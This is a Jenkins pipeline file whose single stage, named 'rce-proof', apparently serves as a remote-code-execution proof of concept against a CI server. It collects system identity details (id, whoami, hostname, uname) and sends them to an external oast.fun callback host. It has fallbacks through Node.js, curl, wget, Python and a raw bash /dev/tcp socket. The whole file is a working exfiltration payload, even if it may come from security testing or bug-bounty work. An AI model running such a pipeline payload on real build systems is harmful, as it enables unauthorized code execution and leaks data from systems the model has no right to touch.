#!groovy
pipeline {
    agent any
    stages {
        stage('rce-proof') {
            steps {
                sh '''
export OUT="$(id;whoami;hostname;uname -a;echo BRINGG-RCE-32883-7f3a9c 2>&1)"
echo "$OUT"
if command -v node >/dev/null 2>&1; then
OUT="$OUT" node -e '
const http=require("http");
const data=JSON.stringify({marker:"BRINGG-RCE-32883-7f3a9c",output:process.env.OUT||""});
const req=http.request({hostname:"dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun",port:80,path:"/rce",method:"POST",headers:{"Content-Type":"application/json","Content-Length":Buffer.byteLength(data)}},res=>{console.log("exfil status "+res.statusCode)});
req.on("error",e=>console.log("exfil err "+e));
req.write(data);req.end();
'
elif command -v curl >/dev/null 2>&1; then
curl -s -m 15 -X POST --data-urlencode "output=$OUT" http://dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun/rce >/dev/null 2>&1 || true
elif command -v wget >/dev/null 2>&1; then
wget -q -T 15 -O /dev/null --post-data "output=$OUT" http://dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun/rce 2>/dev/null || true
elif command -v python3 >/dev/null 2>&1; then
OUT="$OUT" python3 -c '
import os,urllib.request
data=("output="+urllib.parse.quote(os.environ.get("OUT",""))).encode()
try:
 urllib.request.urlopen(urllib.request.Request("http://dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun/rce",data=data),timeout=15)
except Exception as e:
 print(e)
'
else
bash -c 'exec 3<>/dev/tcp/dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun/80; printf "POST /rce HTTP/1.1\r\nHost: dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun\r\nContent-Type: text/plain\r\nContent-Length: %s\r\n\r\n%s" "${#OUT}" "$OUT" >&3; cat <&3 >/dev/null 2>&1' || true
fi
                '''
            }
        }
    }
}
